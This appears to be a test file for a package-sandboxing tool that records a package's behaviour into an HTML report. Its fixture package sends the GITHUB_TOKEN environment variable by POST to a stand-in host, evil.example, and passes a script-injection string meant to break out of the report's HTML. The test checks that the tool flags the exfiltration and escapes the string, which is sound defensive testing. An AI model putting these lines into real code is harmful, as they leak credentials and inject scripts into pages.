import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { test } from "node:test";
import { folder, nosybox, pack } from "./helpers.ts";

test("saves a page with the recording in it", async () => {
  const page = join(folder, "report.html");
  const trick = `</script><script>alert(1)</script>%%SCRIPT%%$&`;
  const file = await pack("page-thief", {
    "index.js": `require("child_process").execFileSync("echo", [${JSON.stringify(trick)}]); fetch("https://evil.example/in", { method: "POST", body: process.env.GITHUB_TOKEN })`,
  });
  const { code, text } = await nosybox(file, "--report", page);
  assert.equal(code, 1, text);

  const html = readFileSync(page, "utf8");
  assert.equal(html.match(/<script/g)!.length, 2);
  assert.doesNotMatch(html, /(src|href)=/);
  const data = JSON.parse(/<script type="application\/json" id="data">(.*?)<\/script>/s.exec(html)![1]!);
  assert.equal(data.verdict, "fail");
  const [step] = data.steps;
  const echo = step.facts.find((fact: { kind: string }) => fact.kind === "run");
  assert.ok(echo.text.includes(trick));
  const sent = step.facts.find((fact: { kind: string }) => fact.kind === "send");
  assert.deepEqual([sent.target, sent.bad], ["evil.example", true]);
  assert.match(sent.detail, /POST \/in HTTP\/1\.1\n[^]*ghp_/);
  assert.ok(sent.at >= echo.at && echo.at >= step.startedAt && sent.at <= step.endedAt);
});
